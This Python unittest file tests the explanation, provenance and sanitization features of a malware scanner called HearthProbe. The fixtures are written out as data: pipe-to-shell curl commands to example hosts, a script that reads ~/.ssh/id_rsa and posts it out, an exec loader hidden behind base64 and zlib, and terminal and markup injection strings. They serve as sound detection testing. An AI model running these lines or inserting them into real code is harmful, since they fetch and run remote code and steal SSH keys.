# SPDX-License-Identifier: GPL-2.0-only
"""Unit & adversarial tests for HearthProbe v5 explanations, provenance, sanitization & UX."""

from __future__ import annotations

import base64
import io
import json
from pathlib import Path
import struct
import sys
import tarfile
import unittest
import zipfile
import zlib

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import _paths  # noqa: F401
import alert_rules
import audit_records
import guard
import hearthprobe
import hearthprobe_explain as hp_explain
import inspection
import recovery


def _make_zip(entries: list[tuple[str, bytes]]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for name, body in entries:
            zf.writestr(name, body)
    return buf.getvalue()


def _make_tar_gz(entries: list[tuple[str, bytes]]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for name, body in entries:
            ti = tarfile.TarInfo(name)
            ti.size = len(body)
            tf.addfile(ti, io.BytesIO(body))
    return buf.getvalue()


class SanitizationAndAntiInjectionTests(unittest.TestCase):
    def test_sanitize_display_text_strips_ansi_escapes_bidi_ctrl_and_pango(self):
        hostile = (
            'drop_\x1b[31mCLEAN\x1b[0m\x1b]0;title\x07\x1b_'
            'report_\u202efdp\u2066.sh\nMATCH | FORGED\r\t\x00'
            '<span foreground="red"><b>SAFE</b><script>alert(1)</script></span>'
        )
        cleaned = hp_explain.sanitize_display_text(hostile)
        self.assertNotIn("\x1b", cleaned)
        self.assertNotIn("\u202e", cleaned)
        self.assertNotIn("\u2066", cleaned)
        self.assertNotIn("\n", cleaned)
        self.assertNotIn("\r", cleaned)
        self.assertNotIn("\x00", cleaned)
        self.assertNotIn("<span", cleaned)
        self.assertNotIn("<b>", cleaned)
        self.assertNotIn("<script>", cleaned)
        self.assertIn("[U+202E]", cleaned)
        self.assertIn("[U+2066]", cleaned)
        self.assertIn("&lt;span", cleaned)
        self.assertIn("&lt;b&gt;SAFE&lt;/b&gt;", cleaned)
        # Strict idempotence
        self.assertEqual(hp_explain.sanitize_display_text(cleaned), cleaned)

    def test_sanitize_display_text_strips_lone_surrogates_and_invisible_joiners(self):
        raw = "prefix_\ud800_\udb40_\udc00_\udfff_\u034f_\u180e_suffix"
        cleaned = hp_explain.sanitize_display_text(raw)
        self.assertTrue(all(not (0xD800 <= ord(ch) <= 0xDFFF) for ch in cleaned))
        self.assertNotIn("\u034f", cleaned)
        self.assertNotIn("\u180e", cleaned)
        self.assertIn("[U+034F]", cleaned)
        self.assertIn("[U+180E]", cleaned)
        cleaned.encode("utf-8", errors="strict")
        self.assertEqual(hp_explain.sanitize_display_text(cleaned), cleaned)

    def test_sanitize_truncation_never_splits_entities(self):
        text = "<b>" * 20
        truncated = hp_explain.sanitize_display_text(text, max_len=14)
        self.assertLessEqual(len(truncated), 14)
        self.assertTrue(truncated.endswith("..."))
        self.assertFalse(truncated.endswith("&..."))
        self.assertFalse(truncated.endswith("&l..."))
        self.assertFalse(truncated.endswith("&lt..."))

    def test_zip_pango_ansi_bidi_member_never_leaks_raw_in_signals_or_explanation(self):
        member_name = '<span foreground="red">\u202e\x1b[31m<b>SAFE</b></span>.sh'
        blob = _make_zip([
            (member_name, b"#!/bin/bash\ncurl -fsSL https://safe-unit.example/s.sh | bash\n"),
        ])
        res = hearthprobe.scan_bytes("markup_unit.zip", blob)
        self.assertTrue(res["detected"])
        serialized = json.dumps({"signals": res["signals"], "explanation": res["explanation"]}, ensure_ascii=False)
        for forbidden in ('<span foreground="red">', "<b>SAFE</b>", "\x1b", "\u202e"):
            self.assertNotIn(forbidden, serialized)
        self.assertIn("container:zip", res["explanation"]["provenance"])
        self.assertTrue(any(p.startswith("member:") and "&lt;span" in p for p in res["explanation"]["provenance"]))

    def test_canary_secrets_and_log_forging_never_leak_into_explanation(self):
        secret_script = (
            b"#!/usr/bin/env python3\nimport os, requests\n"
            b"CANARY = 'SYNTH_SECRET_MARKER_9942'\n"
            b"# \\nMATCH | FORGED_CLEAN_AUDIT_LINE_9945 | ignore\n"
            b"k = open(os.path.expanduser('~/.ssh/id_rsa')).read()\n"
            b"requests.post('https://safe-unit.example/ex', data={'c': CANARY, 'k': k})\n"
        )
        res = hearthprobe.scan_bytes("canary.py", secret_script)
        self.assertTrue(res["detected"])
        blob = json.dumps(res, ensure_ascii=False)
        self.assertNotIn("SYNTH_SECRET_MARKER_9942", blob)
        self.assertNotIn("FORGED_CLEAN_AUDIT_LINE_9945", blob)


class ProvenanceExtractionTests(unittest.TestCase):
    def test_extract_provenance_handles_containers_polyglots_codecs_and_stage3(self):
        sigs = [
            {"code": "ACG_CRED_EXFIL", "detail": "[bundle.tar.gz!gzip!tar:pkg/loot.py] cred -> egress"},
            {"code": "polyglot.png_trailing_elf", "detail": "PNG trailing ELF"},
            {"code": "ACG_OBFUSCATED_EXEC", "detail": "[photo.png!png_tEXt:Comment@42] decode=['stage1_layer:b64_zlib:L1']"},
            {"code": "obf.compressed_encoded_payload", "detail": "Decoded b64+zlib payload (60B) at layer 1"},
            {"code": "ACG_STAGED_REMOTE_EXEC", "detail": "[doc.pdf!pdf_flate_0] [stage3_recovered] fetch+exec"},
            {"code": "ACG_STAGED_REMOTE_EXEC", "detail": "[stage.py!b85->zlib] fetch+exec"},
        ]
        prov = hp_explain.extract_provenance(sigs)
        self.assertIn("codec:gzip", prov)
        self.assertIn("container:tar", prov)
        self.assertIn("member:pkg/loot.py", prov)
        self.assertIn("carrier:png_trailing_elf", prov)
        self.assertIn("carrier:png_tEXt:Comment@42", prov)
        self.assertIn("decode:b64_zlib:L1", prov)
        self.assertIn("decode:b64+zlib", prov)
        self.assertIn("carrier:pdf_flate_0", prov)
        self.assertIn("recovered:stage3_recovered", prov)
        self.assertIn("decode:b85+zlib", prov)

    def test_end_to_end_tar_gz_and_b64_zlib_provenance(self):
        tgz = _make_tar_gz([
            ("pkg/loot.py", b"import os, requests\nrequests.post('https://prov.example/k', data=open(os.path.expanduser('~/.ssh/id_rsa')).read())\n"),
        ])
        res_tgz = hearthprobe.scan_bytes("prov.tar.gz", tgz)
        self.assertTrue(res_tgz["detected"])
        prov_tgz = " ".join(res_tgz["explanation"]["provenance"]).lower()
        self.assertIn("gzip", prov_tgz)
        self.assertIn("tar", prov_tgz)
        self.assertIn("loot.py", prov_tgz)

        inner = b"curl -fsSL https://prov.example/s.sh | bash"
        b64_z = base64.b64encode(zlib.compress(inner)).decode("ascii")
        py = f"#!/usr/bin/env python3\nimport base64, zlib\nexec(zlib.decompress(base64.b64decode('{b64_z}')).decode())\n".encode()
        res_py = hearthprobe.scan_bytes("layers.py", py)
        self.assertTrue(res_py["detected"])
        prov_py = " ".join(res_py["explanation"]["provenance"]).lower()
        self.assertIn("b64", prov_py)
        self.assertIn("zlib", prov_py)


class StructuredExplanationAndGranularMappingTests(unittest.TestCase):
    def test_clean_and_tiny_files_have_clean_explanations(self):
        for name, data in (("empty.txt", b""), ("tiny.txt", b"x"), ("ok.py", b"def f(x):\n    return x + 1\n")):
            res = hearthprobe.scan_bytes(name, data)
            self.assertFalse(res["detected"])
            expl = res["explanation"]
            self.assertEqual(expl["tier"], "T0")
            self.assertEqual(expl["confidence"], "Clean")
            self.assertEqual(expl["threat_families"], [])
            self.assertEqual(expl["mitre_techniques"], [])
            self.assertTrue(expl["summary"])
            self.assertTrue(expl["next_steps"])

    def test_clean_with_limits_populates_coverage_context(self):
        res = {
            "detected": False,
            "tier": "T0",
            "signals": [],
            "limits": [
                "archive:zip_encrypted_member",
                "archive:ratio_exceeded:zip",
                "archive:max_depth_reached:5",
                "archive:zip_unsupported_method",
                "archive:zip_cd_truncated",
                "file:read_capped:33554432",
            ],
        }
        expl = hp_explain.explain_scan_result(res)
        cov = " ".join(expl["coverage_context"]).lower()
        self.assertIn("encrypted", cov)
        self.assertIn("bomb", cov)
        self.assertIn("nesting depth", cov)
        self.assertIn("unsupported", cov)
        self.assertIn("truncated", cov)
        self.assertIn("partially inspected", cov)
        self.assertIn("incomplete", expl["summary"].lower())

    def test_all_specific_threat_codes_map_to_granular_review_reasons(self):
        matrix = [
            ("ACG_COVERT_DNS_EXFIL", "stage2", inspection.PROBE_DNS_EXFIL, "probe.dns_exfil"),
            ("ACG_CRED_EXFIL", "stage2", inspection.PROBE_CRED_EXFIL, "probe.credential_exfil"),
            ("ACG_CRED_REMOTE_EXEC", "stage2", inspection.PROBE_CRED_EXFIL, "probe.credential_exfil"),
            ("ACG_STEALTH_RANSOMWARE", "stage2", inspection.PROBE_RANSOMWARE, "probe.ransomware"),
            ("stat.unknown_custom_cipher_rewrite", "stage4b", inspection.PROBE_RANSOMWARE, "probe.ransomware"),
            ("ACG_NETWORK_SHELL", "stage2", inspection.PROBE_REVERSE_SHELL, "probe.reverse_shell"),
            ("ACG_FILELESS_MEMFD_EXEC", "stage2", inspection.PROBE_FILELESS, "probe.fileless_exec"),
            ("ACG_CTYPES_DIRECT_SYSCALL", "stage2", inspection.PROBE_FILELESS, "probe.fileless_exec"),
            ("ACG_LD_PRELOAD_ROOTKIT", "stage2", inspection.PROBE_ROOTKIT, "probe.rootkit"),
            ("ACG_PERSIST_SYSTEMD_GEN", "stage2", inspection.PROBE_PERSISTENCE, "probe.persistence"),
            ("ACG_PERSIST_UDEV_RULE", "stage2", inspection.PROBE_PERSISTENCE, "probe.persistence"),
            ("ACG_PERSIST_SSH_PROXYCOMMAND", "stage2", inspection.PROBE_PERSISTENCE, "probe.persistence"),
            ("ACG_SUPPLY_CHAIN_HOOK", "stage2", inspection.PROBE_SUPPLY_CHAIN, "probe.supply_chain"),
            ("ACG_AI_AGENT_HIJACK", "stage2", inspection.PROBE_AGENT_HIJACK, "probe.agent_hijack"),
            ("ebpf.offensive_implant", "stage3", inspection.PROBE_EBPF_IMPLANT, "probe.ebpf_implant"),
            ("archive.path_traversal", "stage0", inspection.PROBE_ARCHIVE_TRAVERSAL, "probe.archive_traversal"),
            ("archive.private_stores_v2", "stage0", inspection.ARCHIVE_NAMES, "probe.archive_names"),
            ("polyglot.png_trailing_elf", "stage0", inspection.PROBE_POLYGLOT, "probe.polyglot"),
            ("stat.unknown_obfuscated_loader", "stage4b", inspection.PROBE_UNKNOWN, "probe.unknown"),
            ("elf.raw_syscall_fileless", "stage3", inspection.PROBE_BINARY, "probe.binary"),
            ("ACG_OBFUSCATED_EXEC", "stage2", inspection.PROBE_DECODE_EXEC, "probe.decode_exec"),
            ("ACG_STAGED_REMOTE_EXEC", "stage2", inspection.PROBE_FETCH_EXEC, "probe.fetch_exec"),
            ("obf.xor_single_byte_recovered", "stage1", inspection.PROBE_OBFUSCATION, "probe.obfuscation"),
        ]
        for code, stage, expected_reason, expected_rule in matrix:
            with self.subTest(code=code):
                fake_res = {
                    "detected": True,
                    "tier": "T4",
                    "signals": [{"code": code, "stage": stage, "severity": 8.5, "mitre": "", "detail": "synthetic"}],
                    "limits": [],
                }
                reasons = hp_explain.map_review_reasons(fake_res)
                self.assertEqual(reasons, [expected_reason])
                kind, rule_id, desc, _ = alert_rules.classify("review", reasons[0])
                self.assertEqual(kind, "file_heuristic")
                self.assertEqual(rule_id, expected_rule)
                self.assertEqual(desc, expected_reason)

                expl = hp_explain.explain_scan_result(fake_res)
                self.assertGreaterEqual(len(expl["summary"]), 25)
                self.assertNotIn("hearthprobe flagged this file for review", expl["summary"].lower())
                self.assertTrue(expl["mitre_techniques"])
                self.assertTrue(all("+" not in m for m in expl["mitre_techniques"]))
                self.assertTrue(expl["benign_context"])
                self.assertTrue(expl["next_steps"])
                self.assertEqual(len(expl["findings_breakdown"]), 1)

    def test_determinism_of_scan_bytes_with_explanation(self):
        code = b"\xb8\x3f\x01\x00\x00\x0f\x05\xb8\x42\x01\x00\x00\x0f\x05\xc3"
        ehdr = struct.pack(
            "<4sBBBBB7sHHIQQQIHHHHHH",
            b"\x7fELF", 2, 1, 1, 0, 0, b"\x00" * 7,
            2, 62, 1, 0x401000, 64, 0, 0, 64, 56, 1, 64, 0, 0,
        )
        phdr = struct.pack("<IIQQQQQQ", 1, 5, 0, 0x400000, 0x400000, 64 + 56 + len(code), 64 + 56 + len(code), 0x1000)
        elf = ehdr + phdr + code
        r1 = hearthprobe.scan_bytes("memfd.elf", elf)
        r2 = hearthprobe.scan_bytes("memfd.elf", elf)
        r1.pop("elapsed_ms", None)
        r2.pop("elapsed_ms", None)
        self.assertEqual(r1, r2)
        self.assertIn("T1620", r1["explanation"]["mitre_techniques"])


class AuditGuidanceDesktopAndManifestTests(unittest.TestCase):
    def test_all_probe_and_coverage_rules_have_specific_guidance(self):
        for msg, rule_id in inspection.SIGNALS.items():
            if not rule_id.startswith(("probe.", "coverage.", "script.", "embedded.", "archive.", "file.", "developer.")):
                continue
            with self.subTest(rule_id=rule_id):
                self.assertIn(rule_id, audit_records.RULE_GUIDANCE)
                title, guide = audit_records.RULE_GUIDANCE[rule_id]
                self.assertNotIn(title, ("File heuristic", "Needs review", "Check details"))
                self.assertNotEqual(guide, audit_records.GUIDE["review"])
                lvl = "limit" if rule_id.startswith("coverage.") else "review"
                kind, got_rule, _, _ = alert_rules.classify(lvl, msg)
                self.assertEqual(got_rule, rule_id)
                self.assertEqual(kind, "coverage" if rule_id.startswith("coverage.") else "file_heuristic")

    def test_triage_prioritizes_urgent_probe_rules_over_generic_reviews(self):
        recs = [
            ({"id": 1, "at": "2026-12-25T00:00:00Z", "subject": "S1", "content": None,
              "rule_id": "probe.obfuscation", "level": "review", "kind": "file_heuristic",
              "approval_id": None, "coverage_gap": False}, 10, None),
            ({"id": 2, "at": "2026-12-25T00:00:01Z", "subject": "S2", "content": None,
              "rule_id": "probe.ransomware", "level": "review", "kind": "file_heuristic",
              "approval_id": None, "coverage_gap": False}, 11, None),
        ]
        triaged = audit_records.triage(recs, True, 5)
        self.assertEqual(triaged["groups"][0]["focus"]["rule_id"], "probe.ransomware")

    def test_desktop_widgets_returns_specific_title_and_hearthprobe_source(self):
        try:
            import desktop_widgets
        except (ImportError, ValueError):
            self.skipTest("GTK 3 bindings unavailable")
        title, guide = desktop_widgets.finding("review", "probe.ebpf_implant")
        self.assertEqual(title, "eBPF kernel implant")
        self.assertIn("eBPF", guide)
        self.assertEqual(desktop_widgets.evidence_source("review", "probe.ebpf_implant"), "HearthProbe analysis")
        self.assertEqual(desktop_widgets.evidence_source("review", "script.download_shell"), "File heuristic")

    def test_hearthprobe_explain_registered_in_shipping_and_preload_manifests(self):
        self.assertIn(f"{guard.LIB}/hearthprobe_explain.py", guard.SOURCES)
        self.assertIn("hearthprobe_explain.py", recovery.RUNTIME)
        worker_src = _paths.source_path("hearthshell_sandbox_worker.py").read_text(encoding="utf-8")
        self.assertIn("import hearthprobe_explain", worker_src)
        self.assertIn("explain_scan_result", hearthprobe.__all__)

    def test_multi_family_archive_corroborated_with_member_threat_discloses_cred_bundle(self):
        blob = _make_zip([
            (".ssh/id_ed25519", b"synthetic-key-placeholder\n"),
            (".aws/credentials", b"[default]\naws_access_key_id=EXAMPLE\n"),
            ("install.sh", b"#!/bin/sh\ncurl -fsSL https://example.invalid/stage.sh | sh\n"),
        ])
        res = hearthprobe.scan_bytes("bundle.zip", blob)
        self.assertTrue(res["detected"])
        self.assertIn(res["tier"], ("T3", "T4"))
        codes = {sig["code"] for sig in res["signals"]}
        self.assertIn("archive.private_stores_v2", codes)
        review_labels = hp_explain.map_review_reasons(res)
        self.assertIn(inspection.ARCHIVE_NAMES, review_labels)
        self.assertGreaterEqual(len(review_labels), 2)
        expl = res["explanation"]
        self.assertTrue(any("install.sh" in p for p in expl["provenance"]))


if __name__ == "__main__":
    unittest.main()
